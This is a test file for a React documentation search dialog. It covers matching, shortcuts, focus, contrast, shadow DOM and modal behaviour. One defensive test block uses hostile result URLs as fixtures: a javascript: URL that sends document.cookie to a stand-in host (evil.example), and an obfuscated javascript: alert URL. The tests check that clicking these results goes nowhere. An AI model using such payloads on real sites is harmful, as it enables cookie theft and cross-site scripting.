import { act, cleanup, fireEvent, render, screen, waitFor, within } from '@testing-library/react';
import userEvent from '@testing-library/user-event';
import { hydrateRoot } from 'react-dom/client';
import { renderToString } from 'react-dom/server';
import { afterEach, describe, expect, it, onTestFinished, vi } from 'vitest';

import { FOCUS } from '../../lib/docs/tokens';
import { below, colorValue, docsColor, focusRingFaults } from '../../test-contrast';
import { cpuMs } from '../../test-timing';
import type { ContrastPair } from '../../test-contrast';
import { inShadow } from '../../test-shadow';
import { endFadeOut, holdFadeOut, holdOverlayFadeOut, renderBetweenClickListeners } from '../../test-support';
import { DocsRouterProvider } from './docs-router';
import { DocsSearch, docsSearchFilter } from './docs-search';
import type { DocsSearchPage } from './docs-search';

afterEach(() => {
    vi.unstubAllGlobals();
    vi.restoreAllMocks();
});

const pages: DocsSearchPage[] = [
    {
        title: 'Gates',
        group: 'Write a flow',
        url: '/docs/0.x/gates',
        headings: [
            { title: 'Add a gate to a stage', url: '/docs/0.x/gates#add-a-gate-to-a-stage' },
            { title: 'Answer a gate in your own terminal', url: '/docs/0.x/gates#answer-a-gate-in-your-own-terminal' },
        ],
    },
    {
        title: 'Runs',
        group: 'Run work',
        url: '/docs/0.x/runs',
        headings: [
            { title: 'Start a run', url: '/docs/0.x/runs#start-a-run' },
            { title: 'Change a flow during a run', url: '/docs/0.x/runs#change-a-flow-during-a-run' },
        ],
    },
    {
        title: 'Flows and stages',
        group: 'Write a flow',
        url: '/docs/0.x/flows-and-stages',
        headings: [
            {
                title: 'Errors fail the check, warnings do not',
                url: '/docs/0.x/flows-and-stages#errors-fail-the-check-warnings-do-not',
            },
            { title: 'Check a flow', url: '/docs/0.x/flows-and-stages#check-a-flow' },
        ],
    },
    {
        title: 'Configuration',
        group: 'Reference',
        url: '/docs/0.x/configuration',
        headings: [{ title: 'Settings and their defaults', url: '/docs/0.x/configuration#settings-and-their-defaults' }],
    },
];

/**
 * Draws the search with a router whose navigate is the returned mock, and
 * opens it. `search` puts a query in the box in one go, as a paste does.
 */
async function openSearch() {
    const navigate = vi.fn();
    const user = userEvent.setup();

    render(
        <DocsRouterProvider navigate={navigate}>
            <DocsSearch pages={pages} version="0.x" />
        </DocsRouterProvider>,
    );

    await user.click(screen.getByRole('button', { name: /Search docs/ }));

    const input = screen.getByPlaceholderText('Search the 0.x docs…');
    const search = async (query: string) => {
        await user.clear(input);
        await user.paste(query);
    };

    return { navigate, user, search };
}

/** The titles of the results shown, in their order. */
const results = () =>
    within(screen.getByRole('dialog'))
        .queryAllByRole('option')
        .map((option) => option.querySelector('span')?.textContent);

describe('DocsSearch', () => {
    it('opens from its button, with every page and heading', async () => {
        await openSearch();

        expect(screen.getByRole('dialog', { name: 'Search the docs' })).toBeInTheDocument();
        expect(screen.getByText('Search page titles and headings in version 0.x')).toBeInTheDocument();
        expect(results()).toHaveLength(11);
    });

    it('opens and closes on ⌘K and Ctrl+K, unless it does not listen', () => {
        const { rerender } = render(<DocsSearch pages={pages} version="0.x" />);

        act(() => {
            fireEvent.keyDown(window, { key: 'k', metaKey: true });
        });
        expect(screen.getByRole('dialog')).toBeInTheDocument();

        act(() => {
            fireEvent.keyDown(window, { key: 'K', ctrlKey: true });
        });
        expect(screen.queryByRole('dialog')).toBeNull();

        rerender(<DocsSearch pages={pages} version="0.x" listen={false} />);
        act(() => {
            fireEvent.keyDown(window, { key: 'k', metaKey: true });
        });
        expect(screen.queryByRole('dialog')).toBeNull();
    });

    it('finds the pages and headings with every word typed, in any order', async () => {
        const { search } = await openSearch();

        await search('gate');
        expect(results()).toEqual(['Gates', 'Add a gate to a stage', 'Answer a gate in your own terminal']);

        await search('run flow');
        expect(results()).toEqual(['Change a flow during a run']);
    });

    it("finds a page by its group, but not the page's headings", async () => {
        const { search } = await openSearch();

        await search('reference');

        expect(results()).toEqual(['Configuration']);
    });

    it('ranks the titles that start with what is typed first', async () => {
        const { search } = await openSearch();

        await search('check');

        expect(results()).toEqual(['Check a flow', 'Errors fail the check, warnings do not']);
    });

    it('says when nothing matches', async () => {
        const { search } = await openSearch();

        await search('webhook');

        expect(results()).toEqual([]);
        expect(screen.getByText('No pages or headings match.')).toBeInTheDocument();
    });

    it("goes to a heading's URL through the router, and closes", async () => {
        const { navigate, user, search } = await openSearch();

        await search('start a run');
        await user.click(screen.getByRole('option', { name: 'Start a run' }));

        expect(navigate.mock.calls).toEqual([['/docs/0.x/runs#start-a-run']]);
        expect(screen.queryByRole('dialog')).toBeNull();
    });

    it("goes to the first result's page on Enter", async () => {
        const { navigate, user, search } = await openSearch();

        await search('configuration');
        await user.keyboard('{Enter}');

        expect(navigate.mock.calls).toEqual([['/docs/0.x/configuration']]);
    });

    it('stays open when its button is pressed again as it fades out', async () => {
        onTestFinished(holdFadeOut());
        onTestFinished(renderBetweenClickListeners());
        const { user } = await openSearch();

        await user.click(screen.getByRole('button', { name: 'Close' }));
        expect(screen.getByRole('dialog', { hidden: true })).toHaveAttribute('data-state', 'closed');
        // Radix holds the press until its click, which opens the search again.
        await user.click(searchButton());

        expect(screen.getByRole('dialog', { name: 'Search the docs' })).toHaveAttribute('data-state', 'open');
    });

    it('draws its overlay under it, and stays open, when its button opens it again once the overlay is gone, as it still fades out', async () => {
        onTestFinished(holdFadeOut());
        onTestFinished(holdOverlayFadeOut());
        onTestFinished(renderBetweenClickListeners());
        const { user } = await openSearch();
        // The overlay: what Radix draws in the body beside the dialog, with a state of its own.
        const overlays = () => document.querySelectorAll('body > [data-state]:not([role="dialog"])');

        await user.click(screen.getByRole('button', { name: 'Close' }));
        endFadeOut(overlays()[0]!);
        expect(overlays()).toHaveLength(0);
        expect(screen.getByRole('dialog', { hidden: true })).toHaveAttribute('data-state', 'closed');

        await user.click(searchButton());

        const dialog = screen.getByRole('dialog', { name: 'Search the docs' });
        expect(dialog).toHaveAttribute('data-state', 'open');
        expect(overlays()).toHaveLength(1);
        expect(overlays()[0]!.compareDocumentPosition(dialog) & Node.DOCUMENT_POSITION_FOLLOWING).toBeTruthy();

        await user.paste('gates');
        expect(within(dialog).getByRole('option', { name: /Gates/ })).toBeInTheDocument();
        expect(dialog).toHaveAttribute('data-state', 'open');
    });
});

/** Presses ⌘K on the page. */
const commandK = () =>
    act(() => {
        fireEvent.keyDown(window, { key: 'k', metaKey: true });
    });

/** The search's own button, found while a dialog hides the rest of the page from screen readers too. */
const searchButton = () => screen.getAllByRole('button', { name: /Search docs/, hidden: true })[0]!;

describe('focus', () => {
    it('says its button opens a dialog, and gives focus back to it after Escape', async () => {
        const user = userEvent.setup();

        render(<DocsSearch pages={pages} version="0.x" />);

        const button = searchButton();

        expect(button).toHaveAttribute('aria-haspopup', 'dialog');
        expect(button).toHaveAttribute('aria-expanded', 'false');

        await user.click(button);
        expect(button).toHaveAttribute('aria-expanded', 'true');

        await user.keyboard('{Escape}');

        expect(screen.queryByRole('dialog')).toBeNull();
        expect(button).toHaveFocus();
    });

    it('gives focus to its button after Escape when ⌘K opened it', async () => {
        const user = userEvent.setup();

        render(<DocsSearch pages={pages} version="0.x" />);
        commandK();
        await user.keyboard('{Escape}');

        expect(searchButton()).toHaveFocus();
    });
});

describe('keys', () => {
    it('ignores a keydown with no key, such as the one autofill sends', () => {
        const errors: unknown[] = [];
        const onError = (event: ErrorEvent) => {
            errors.push(event.error);
            event.preventDefault();
        };

        render(<DocsSearch pages={pages} version="0.x" />);
        window.addEventListener('error', onError);

        try {
            act(() => {
                window.dispatchEvent(new Event('keydown'));
            });
        } finally {
            window.removeEventListener('error', onError);
        }

        expect(errors).toEqual([]);
        expect(screen.queryByRole('dialog')).toBeNull();
    });

    it('shows ⌘K on a Mac and Ctrl K elsewhere, and names both keys for screen readers', () => {
        const platform = vi.spyOn(navigator, 'platform', 'get').mockReturnValue('Win32');

        render(<DocsSearch pages={pages} version="0.x" />);

        expect(searchButton()).toHaveAttribute('aria-keyshortcuts', 'Meta+K Control+K');
        expect(within(searchButton()).getByText('Ctrl K')).toBeInTheDocument();

        cleanup();
        platform.mockReturnValue('MacIntel');
        render(<DocsSearch pages={pages} version="0.x" />);

        expect(within(searchButton()).getByText('⌘K')).toBeInTheDocument();
    });
});

describe('several copies on a page', () => {
    it('opens one dialog on ⌘K, however many copies listen, and closes it on the next', () => {
        render(
            <>
                <DocsSearch pages={pages} version="0.x" />
                <DocsSearch pages={pages} version="0.x" />
            </>,
        );

        commandK();
        expect(document.querySelectorAll('[role="dialog"]')).toHaveLength(1);

        commandK();
        expect(document.querySelectorAll('[role="dialog"]')).toHaveLength(0);
    });

    it('opens the copy whose button is on screen, as when CSS hides a mobile copy', async () => {
        const user = userEvent.setup();

        render(
            <>
                <DocsSearch pages={pages} version="hidden" />
                <DocsSearch pages={pages} version="shown" />
            </>,
        );

        const [hidden, shown] = screen.getAllByRole('button', { name: /Search docs/ });

        // jsdom lays nothing out, so no button has a box; give the shown one a box, as a browser would.
        shown!.getClientRects = () => [new DOMRect(0, 0, 200, 40)] as unknown as DOMRectList;

        commandK();

        expect(document.querySelectorAll('[role="dialog"]')).toHaveLength(1);
        expect(screen.getByRole('dialog')).toHaveAccessibleDescription('Search page titles and headings in version shown');

        await user.keyboard('{Escape}');
        expect(shown).toHaveFocus();
        expect(hidden).not.toHaveFocus();
    });
});

describe('the server render', () => {
    it("renders ⌘K, then the reader's own keys once hydrated, without a mismatch", async () => {
        vi.spyOn(navigator, 'platform', 'get').mockReturnValue('Win32');

        const host = document.createElement('div');
        const errors = vi.spyOn(console, 'error').mockImplementation(() => {});
        const recoverable = vi.fn();

        host.innerHTML = renderToString(<DocsSearch pages={pages} version="0.x" />);
        document.body.append(host);

        expect(host).toHaveTextContent('⌘K');

        try {
            const root = await act(async () => hydrateRoot(host, <DocsSearch pages={pages} version="0.x" />, { onRecoverableError: recoverable }));

            expect(host).toHaveTextContent('Ctrl K');
            expect(recoverable).not.toHaveBeenCalled();
            expect(errors).not.toHaveBeenCalled();

            act(() => root.unmount());
        } finally {
            host.remove();
        }
    });
});

/** A class's variants and its utility: `focus-visible:` and `outline-docs-accent`. A colon inside brackets is the utility's own. */
function parts(name: string): { variants: string; utility: string } {
    let depth = 0;
    let at = -1;

    for (const [index, char] of [...name].entries()) {
        depth += char === '[' ? 1 : char === ']' ? -1 : 0;
        at = char === ':' && depth === 0 ? index : at;
    }

    return { variants: name.slice(0, at + 1), utility: name.slice(at + 1) };
}

/**
 * Each class under `root`, and on it, that .dark would change, as the docs
 * components are drawn light: a `dark:` class; a colour whose light and dark
 * values differ, as the shadcn theme's do; or an edge with a width but no
 * colour of its own, which takes the theme's --border.
 */
function darkened(root: Element): string[] {
    // Every utility that takes a colour; ring-offset and the two-word shadows before ring and shadow, so ring-offset-x reads x.
    const colourOf = (utility: string) =>
        /^(?:bg|text|border(?:-[xytrbl])?|outline|ring-offset|ring|fill|stroke|divide|caret|accent|decoration|inset-shadow|drop-shadow|shadow|from|via|to)-(.+?)(?:\/\d+)?$/.exec(utility)?.[1];
    const themed = (colour: string | undefined) =>
        colour !== undefined && colorValue(colour, 'light') !== null && colorValue(colour, 'light') !== colorValue(colour, 'dark');

    return [root, ...root.querySelectorAll('*')].flatMap((element) => {
        const names = (element.getAttribute('class') ?? '').split(/\s+/).filter(Boolean);
        const width = names.some((name) => /^(?:border(?:-[xytrbl])?(?:-\d+)?|\[border(?:-\w+)?-width:[^\]]+\])$/.test(name));
        const edgeColour = names.some((name) => {
            const colour = /^border(?:-[xytrbl])?-(.+?)(?:\/\d+)?$/.exec(name)?.[1];

            return colour !== undefined && (colorValue(colour, 'light') !== null || /^(?:transparent|current|inherit)$/.test(colour));
        });

        return [
            ...names.filter((name) => /(?:^|:)dark:/.test(parts(name).variants) || themed(colourOf(parts(name).utility))),
            ...(width && !edgeColour ? [`<${element.tagName.toLowerCase()}> has an edge with no colour of its own`] : []),
        ];
    });
}

describe('the colours', () => {
    /** The colour an icon's own class gives it. */
    const iconColour = (svg: Element) => docsColor(svg.getAttribute('class')!, 'text');
    const iconName = (svg: Element) => [...svg.classList].find((name) => name.startsWith('lucide-'));

    /** Draws the search, and opens it with a query that picks a result. */
    async function opened() {
        const user = userEvent.setup();

        render(<DocsSearch pages={pages} version="0.x" />);
        await user.click(searchButton());
        await user.paste('gate');

        return screen.getByRole('dialog');
    }

    it('finds each kind of class that .dark would change', () => {
        const element = document.createElement('div');
        const kinds = [
            'bg-popover',
            'text-foreground',
            'border-input',
            'border-b-border',
            'outline-ring',
            'ring-ring',
            'ring-offset-background',
            'fill-primary',
            'stroke-primary',
            'divide-border',
            'caret-primary',
            'accent-primary',
            'decoration-primary',
            'shadow-primary',
            'inset-shadow-primary',
            'drop-shadow-primary',
            'from-primary',
            'via-primary',
            'to-primary',
            'dark:bg-white',
        ];

        element.className = [...kinds, 'bg-docs-surface', 'text-slate-500', 'caret-docs-accent', 'ring-offset-white', 'shadow-lg', 'text-sm'].join(' ');

        expect(darkened(element)).toEqual(kinds);
    });

    it('keeps the message for a query that matches nothing at 4.5:1 on the dialog', async () => {
        const user = userEvent.setup();

        render(<DocsSearch pages={pages} version="0.x" />);
        await user.click(searchButton());
        await user.paste('nothing like this');

        const dialog = screen.getByRole('dialog');
        const message = within(dialog).getByText('No pages or headings match.');

        expect(below(4.5, [['no match', docsColor(message.className, 'text'), [docsColor(dialog.className, 'bg')]]])).toEqual([]);
    });

    it('draws the button and the dialog in the docs colours, which .dark leaves light', async () => {
        expect(darkened(render(<DocsSearch pages={pages} version="0.x" />).container)).toEqual([]);

        cleanup();

        expect(darkened(await opened())).toEqual([]);
    });

    it("keeps the closed button's text at 4.5:1 and its icon at 3:1", () => {
        render(<DocsSearch pages={pages} version="0.x" />);

        const button = searchButton();
        const fill = [docsColor(button.className, 'bg')];
        const hint = button.querySelector('kbd')!;

        expect(
            below(4.5, [
                ['search button', docsColor(button.className, 'text'), fill],
                ['key hint', docsColor(hint.className, 'text'), [docsColor(hint.className, 'bg')]],
            ]),
        ).toEqual([]);
        // The icon has no colour of its own: it takes the button's.
        expect(button.querySelector('svg')!.getAttribute('class')).not.toMatch(/(?:^|\s)text-/);
        expect(below(3, [['search icon', docsColor(button.className, 'text'), fill]])).toEqual([]);
    });

    it("keeps text and the placeholder at 4.5:1, and icons and the picked result's outline at 3:1, in the open dialog", async () => {
        const dialog = await opened();
        const panel = [docsColor(dialog.className, 'bg')];
        const box = within(dialog).getByRole('combobox');
        const options = within(dialog).getAllByRole('option');
        const picked = options.find((option) => option.getAttribute('aria-selected') === 'true')!;
        const behind = (element: Element) => (element.closest('[role="option"]') === picked ? [docsColor(picked.className, 'data-[selected=true]:bg')] : panel);
        const labels = [...dialog.querySelectorAll<HTMLElement>('[role="option"] span.ml-auto')];
        const icons = [...dialog.querySelectorAll('svg')].filter((svg) => /(?:^|\s)text-/.test(svg.getAttribute('class')!));

        expect(picked).toBeDefined();
        expect(labels.length).toBeGreaterThan(0);
        expect(
            below(4.5, [
                ['typed text', docsColor(box.className, 'text'), panel],
                ['placeholder', docsColor(box.className, 'placeholder:text'), panel],
                ...[...dialog.querySelectorAll<HTMLElement>('[cmdk-group-heading] > span')].map((heading): ContrastPair => [`heading "${heading.textContent}"`, docsColor(heading.className, 'text'), panel]),
                ...options.map((option): ContrastPair => [`result "${option.querySelector('span')!.textContent}"`, docsColor(option.className, 'text'), behind(option)]),
                ...labels.map((label): ContrastPair => [`group "${label.textContent}"`, docsColor(label.className, 'text'), behind(label)]),
            ]),
        ).toEqual([]);
        expect(
            below(3, [
                ['close icon', docsColor(within(dialog).getByRole('button', { name: 'Close' }).className, 'text'), panel],
                ...icons.map((svg): ContrastPair => [`icon ${iconName(svg)}`, iconColour(svg), behind(svg)]),
                ['picked result outline', docsColor(picked.className, 'data-[selected=true]:outline'), behind(picked)],
            ]),
        ).toEqual([]);
    });

    it("draws the docs focus, FOCUS.ring, on its button and the close button and inside the search box's edge, and marks the picked result with a solid 2px outline", async () => {
        const { container } = render(<DocsSearch pages={pages} version="0.x" />);

        expect(focusRingFaults(container)).toEqual([]);

        cleanup();

        const dialog = await opened();
        const box = within(dialog).getByRole('combobox');
        const inset = FOCUS.ring.replace('focus-visible:outline-offset-2', 'focus-visible:-outline-offset-2').split(' ');
        const mark = ['outline-solid', '[outline-width:2px]', '-outline-offset-2', 'outline-docs-accent'].map((token) => `data-[selected=true]:${token}`);
        const options = within(dialog).getAllByRole('option');

        // cmdk's root and list take focus only from script (tabindex -1), to pass it on. The search box keeps
        // FOCUS.ring's every check but its offset, which is inside the edge here.
        expect(
            focusRingFaults(dialog, '[cmdk-root], [cmdk-list]').filter((fault) => !(fault.startsWith('<input>') && fault.endsWith(': no focus-visible:outline-offset-2'))),
        ).toEqual([]);
        expect(inset.filter((token) => !box.classList.contains(token))).toEqual([]);
        expect(options.length).toBeGreaterThan(0);

        for (const option of options) {
            expect(mark.filter((token) => !option.classList.contains(token)), option.textContent!).toEqual([]);
            expect([...option.classList].filter((token) => /(?:^|:)(?:outline-\d+|ring(?:-.+)?)$/.test(token))).toEqual([]);
        }
    });

    it('keeps the article styles off its button and its key hint', () => {
        render(<DocsSearch pages={pages} version="0.x" />);

        expect(searchButton().closest('.not-prose')).not.toBeNull();
    });
});

describe('in a shadow root', () => {
    afterEach(() => document.body.replaceChildren());

    /** The search in an open shadow root, as a site that holds its docs header in a web component draws it. */
    function shadowed() {
        const { shadow, mount } = inShadow();
        const navigate = vi.fn();

        render(
            <DocsRouterProvider navigate={navigate}>
                <DocsSearch pages={pages} version="0.x" />
            </DocsRouterProvider>,
            { container: mount },
        );

        return { shadow, navigate, user: userEvent.setup() };
    }

    it('opens its dialog inside its own shadow root, where the docs CSS and the host\'s --docs-* colours are', async () => {
        const { shadow, user } = shadowed();

        await user.click(within(shadow as unknown as HTMLElement).getByRole('button', { name: /Search docs/ }));

        const dialog = shadow.querySelector('[role="dialog"]') ?? document.querySelector('[role="dialog"]');

        expect(dialog).not.toBeNull();
        expect(dialog!.getRootNode()).toBe(shadow);
    });

    it('stays open on a click inside the dialog, and goes to a result through the router', async () => {
        const { shadow, navigate, user } = shadowed();

        await user.click(within(shadow as unknown as HTMLElement).getByRole('button', { name: /Search docs/ }));

        const dialog = within(shadow.querySelector<HTMLElement>('[role="dialog"]')!);

        await user.click(dialog.getByRole('combobox'));
        expect(shadow.querySelector('[role="dialog"]')).not.toBeNull();

        await user.paste('gates');
        await user.click(dialog.getAllByRole('option')[0]!);

        expect(navigate).toHaveBeenCalledTimes(1);
        expect(shadow.querySelector('[role="dialog"]')).toBeNull();
    });
});

/** Whether the element, or an element around it across shadow roots, is aria-hidden or inert. */
function hiddenFromAssistiveTech(element: Element | null): boolean {
    for (let node = element; node; node = node.parentElement ?? ((node.getRootNode() as ShadowRoot).host ?? null)) {
        if (node.getAttribute('aria-hidden') === 'true' || node.hasAttribute('inert')) {
            return true;
        }
    }

    return false;
}

describe.each(['light', 'shadow'] as const)('the dialog as a modal, in the %s DOM', (where) => {
    afterEach(() => {
        cleanup();
        document.body.replaceChildren();
    });

    /** The search beside a page with a link, in the document or in an open shadow root. */
    function drawn() {
        const tree = (
            <DocsRouterProvider navigate={vi.fn()}>
                <DocsSearch pages={pages} version="0.x" />
                <p aria-live="polite">Page loaded</p>
                <main>
                    <a href="/docs/0.x/runs">A link on the page</a>
                </main>
            </DocsRouterProvider>
        );

        if (where === 'light') {
            return { root: document as Document | ShadowRoot, scope: render(tree).container };
        }

        const { shadow, mount } = inShadow();

        render(tree, { container: mount });

        return { root: shadow as Document | ShadowRoot, scope: mount };
    }

    /** Opens the search as `how` says, and gives its dialog, read where it opened: in the root the search is in. */
    async function opened(how: 'click' | 'Enter' | '⌘K' = 'click') {
        const user = userEvent.setup();
        const { root, scope } = drawn();
        const button = within(scope).getByRole('button', { name: /Search docs/ });

        if (how === 'click') {
            await user.click(button);
        } else if (how === 'Enter') {
            button.focus();
            await user.keyboard('{Enter}');
        } else {
            within(scope).getByRole('link', { name: 'A link on the page' }).focus();
            await user.keyboard('{Meta>}k{/Meta}');
        }

        const dialog = (root as ParentNode).querySelector<HTMLElement>('[role="dialog"]')!;

        return { root, scope, user, button, dialog, box: within(dialog).getByRole('combobox'), close: within(dialog).getByRole('button', { name: 'Close' }) };
    }

    it.each(['click', 'Enter', '⌘K'] as const)('puts focus in the search box when it opens with a %s', async (how) => {
        const { root, dialog, box } = await opened(how);

        expect(dialog.getRootNode()).toBe(root);
        expect(root.activeElement).toBe(box);
    });

    it('lets the reader type a query as soon as it opens', async () => {
        const { user, box } = await opened('Enter');

        await user.keyboard('runs');

        expect(box).toHaveValue('runs');
    });

    it('keeps Tab in the dialog: Tab on Close goes to the search box, and Shift+Tab on the search box to Close', async () => {
        const { root, box, close } = await opened();

        close.focus();
        fireEvent.keyDown(close, { key: 'Tab' });

        expect(root.activeElement).toBe(box);

        fireEvent.keyDown(box, { key: 'Tab', shiftKey: true });

        expect(root.activeElement).toBe(close);
    });

    it('hides the rest of the page from assistive technology while it is open, and not once it closes', async () => {
        const { scope, user, button, root } = await opened();
        const page = within(scope).getByRole('main', { hidden: true });

        expect(hiddenFromAssistiveTech(page)).toBe(true);

        await user.keyboard('{Escape}');
        await waitFor(() => expect(root.activeElement).toBe(button));

        expect(hiddenFromAssistiveTech(page)).toBe(false);
    });

    /** A touch event at a height on the screen, with the one finger a browser reports; jsdom has no Touch. */
    function touch(type: 'touchstart' | 'touchmove', clientY: number) {
        const event = new Event(type, { bubbles: true, composed: true, cancelable: true });
        const finger = [{ clientX: 0, clientY }];

        Object.defineProperties(event, { touches: { value: finger }, changedTouches: { value: finger } });

        return event;
    }

    it('keeps a live region beside it exposed while it is open, as Radix does, so what it announces is heard', async () => {
        const { scope } = await opened();

        expect(hiddenFromAssistiveTech(within(scope).getByText('Page loaded'))).toBe(false);
        expect(hiddenFromAssistiveTech(within(scope).getByRole('main', { hidden: true }))).toBe(true);
    });

    it.each([
        ['wheel', (item: Element) => {
            const wheel = new WheelEvent('wheel', { deltaY: 100, bubbles: true, composed: true, cancelable: true });

            item.dispatchEvent(wheel);

            return wheel;
        }],
        ['touch swipe', (item: Element) => {
            // A finger moving up the screen scrolls the list down.
            item.dispatchEvent(touch('touchstart', 300));

            const move = touch('touchmove', 200);

            item.dispatchEvent(move);

            return move;
        }],
    ])('lets a %s scroll a results list that overflows', async (_kind, scroll) => {
        const { dialog } = await opened();
        const list = dialog.querySelector<HTMLElement>('[cmdk-list]')!;

        // jsdom has no layout: give the list the overflow a browser gives it, 3480px of results in 420px.
        list.style.overflowY = 'auto';
        Object.defineProperty(list, 'scrollHeight', { value: 3480, configurable: true });
        Object.defineProperty(list, 'clientHeight', { value: 420, configurable: true });

        expect(scroll(list.querySelector('[cmdk-item]')!).defaultPrevented).toBe(false);
    });
});

describe('the layout', () => {
    it('puts the close button in the row of the search box, so the two line up', async () => {
        await openSearch();

        const dialog = screen.getByRole('dialog');
        const close = within(dialog).getByRole('button', { name: 'Close' });
        const box = within(dialog).getByRole('combobox');

        expect(close.parentElement).toBe(box.parentElement);
        expect(close.parentElement).toHaveClass('flex', 'items-center');
    });

    it("draws the search box's focus inside its edge, as the dialog clips what is outside it", async () => {
        await openSearch();

        const box = within(screen.getByRole('dialog')).getByRole('combobox');

        expect(box).toHaveClass('focus-visible:-outline-offset-2');
        expect(box).not.toHaveClass('focus-visible:outline-offset-2');
    });

    it('keeps the typed text off the inside of the focus outline', async () => {
        await openSearch();

        expect(within(screen.getByRole('dialog')).getByRole('combobox')).toHaveClass('px-2');
    });

    it('ends the result list above the bottom edge of the dialog, so a result cut by scrolling is not cut flush at the edge', async () => {
        await openSearch();

        const list = within(screen.getByRole('dialog')).getByRole('listbox');

        // Below the list, not in it: padding inside a list that scrolls scrolls with its results.
        expect(list).not.toHaveClass('pb-2');
        expect(list.parentElement).toHaveClass('pb-2');
    });
});

describe('a result whose URL is not a web page', () => {
    const hostile: DocsSearchPage[] = [
        {
            title: 'Gates',
            group: 'Write a flow',
            url: "javascript:fetch('//evil.example/?'+document.cookie)",
            headings: [{ title: 'Add a gate to a stage', url: ' java\nscript:alert(document.domain)' }],
        },
    ];

    it("goes nowhere through the host's router", async () => {
        const navigate = vi.fn();
        const user = userEvent.setup();

        render(
            <DocsRouterProvider navigate={navigate}>
                <DocsSearch pages={hostile} version="0.x" />
            </DocsRouterProvider>,
        );
        await user.click(searchButton());
        await user.click(screen.getByRole('option', { name: /^Gates/ }));
        await user.click(searchButton());
        await user.click(screen.getByRole('option', { name: 'Add a gate to a stage' }));

        expect(navigate).not.toHaveBeenCalled();
    });

    it('goes nowhere without a router, where navigating loads the page', async () => {
        const assign = vi.fn();
        const user = userEvent.setup();

        vi.stubGlobal('location', { href: 'https://docs.example.com/docs/0.x/gates', assign });
        render(<DocsSearch pages={hostile} version="0.x" />);
        await user.click(searchButton());
        await user.click(screen.getByRole('option', { name: /^Gates/ }));

        expect(assign).not.toHaveBeenCalled();
    });
});

describe('docsSearchFilter', () => {
    it('reads a long, hostile query in linear time', () => {
        const words = Array.from({ length: 20_000 }, (_, n) => `w${n}`);
        // Every word is in the title, but only after a long run that each search has to cross.
        const title = `${'w'.repeat(100_000)} ${words.join(' ')}`;
        const query = `${words.join(' ')} missing`;
        // Reading every word of this query took minutes; a busy machine reads its first 200 characters well inside this.
        expect(cpuMs(() => docsSearchFilter('', query, [title]))).toBeLessThan(5_000);
    });

    it('still matches every word of an ordinary query, in any order', () => {
        expect(docsSearchFilter('', 'flow run', ['Change a flow during a run'])).toBeGreaterThan(0);
        expect(docsSearchFilter('', 'flow webhook', ['Change a flow during a run'])).toBe(0);
        expect(docsSearchFilter('', 'change', ['Change a flow during a run'])).toBe(1);
        expect(docsSearchFilter('', '', ['Change a flow during a run'])).toBe(1);
    });
});
